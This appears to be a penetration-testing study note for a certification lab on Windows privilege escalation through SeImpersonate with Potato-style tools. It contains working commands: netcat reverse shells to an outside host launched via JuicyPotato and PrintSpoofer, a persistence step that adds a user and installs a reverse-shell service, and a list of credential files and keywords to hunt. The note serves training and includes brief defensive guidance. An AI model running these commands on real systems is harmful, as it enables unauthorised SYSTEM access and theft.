```markdown
---
tags:
  - cpts
  - penetration-testing
  - seimpersonate-privilege-escalation
date: "2023-10-18"
status: complete
difficulty: advanced
---

# SeImpersonate & SeAssignPrimaryToken Privilege Escalation

> **🎯 Objective:** Understand and exploit the SeImpersonate and SeAssignPrimaryToken privileges for privilege escalation in Windows environments.

---

## 📋 Overview

SeImpersonate and SeAssignPrimaryToken are powerful privileges that allow escalation from service accounts to SYSTEM level access. These privileges enable processes to impersonate other users' security tokens, commonly exploited through "Potato-style" attacks.

**Key Concepts:**
- Token Impersonation
- Service Account Context
- Potato Attack Family (JuicyPotato, PrintSpoofer, RoguePotato)

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
mssqlclient.py sql_dev@10.129.43.30 -windows-auth
```

### Service-Specific Enumeration
```cmd
SQL> xp_cmdshell whoami /priv
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| SeImpersonatePrivilege Enabled in Service Account | High | Critical |
| Print Spooler Service Available | Medium | High |
| DCOM/NTLM Reflection Capabilities | Low | Medium |

### Misconfiguration Checklist
- [ ] SeImpersonatePrivilege enabled for service accounts
- [ ] Print Spooler service running on target system
- [ ] Network connectivity and tool upload capability

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Potato Attacks (JuicyPotato)
```cmd
# Basic privilege escalation
JuicyPotato.exe -l [listening_port] -p c:\windows\system32\cmd.exe -a "/c [command]" -t *

# Reverse shell example
JuicyPotato.exe -l 53375 -p c:\windows\system32\cmd.exe -a "/c c:\tools\nc.exe 10.10.14.3 8443 -e cmd.exe" -t *
```

### Attack Vector 2: Potato Attacks (PrintSpoofer)
```cmd
# Interactive SYSTEM shell in current console
PrintSpoofer.exe -i -c cmd

# Desktop SYSTEM process (RDP sessions)
PrintSpoofer.exe -d -c cmd

# Reverse shell execution
PrintSpoofer.exe -c "c:\tools\nc.exe 10.10.14.3 8443 -e cmd"
```

### Attack Vector 3: Potato Attacks (RoguePotato)
```cmd
# OXID resolver abuse technique
RoguePotato.exe -i -c cmd
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
whoami
hostname
type C:\Users\Administrator\Desktop\SeImpersonate\flag.txt
```

### Persistence & Lateral Movement
```cmd
# Establish persistence (user creation, services)
net user /add attacker_user password123
sc create MyService binPath= "C:\tools\nc.exe -e cmd 10.10.14.3 8443"
```

---

## 🗺️ Exam Mental Model

```text
SeImpersonate & SeAssignPrimaryToken -> Potato Attacks (JuicyPotato, PrintSpoofer, RoguePotato) -> Privilege Escalation -> Post-Exploitation
```

> [!SUCCESS] SeImpersonate Rule of Thumb
> Always check for `SeImpersonatePrivilege` and `Print Spooler service` availability.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Potato Attacks (JuicyPotato) | Monitor for JuicyPotato.exe execution | Remove SeImpersonate from service accounts |
| Potato Attacks (PrintSpoofer) | Monitor for PrintSpoofer.exe execution and unusual token impersonation events | Implement least-privilege principles |
| Potato Attacks (RoguePotato) | Monitor for OXID resolver abuse techniques | Regular privilege audits |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. SeImpersonate privilege is extremely powerful for privilege escalation.
> 2. Service accounts commonly have this privilege enabled.
> 3. Tool selection depends on target OS version and build.
> 4. Multiple techniques are available - always have backups ready.

---

## 🔗 Related Topics

- [[Privilege Escalation Techniques]]
- [[Windows Services & Daemons]]
- [[Token Impersonation]]

---

## 🧪 Practice

- [ ] HTB Room: ACADEMY-WINLPE-SRV01
- [ ] CTF Challenge: SeImpersonate Privilege Escalation
- [ ] Reproduce exploit manually without tools
```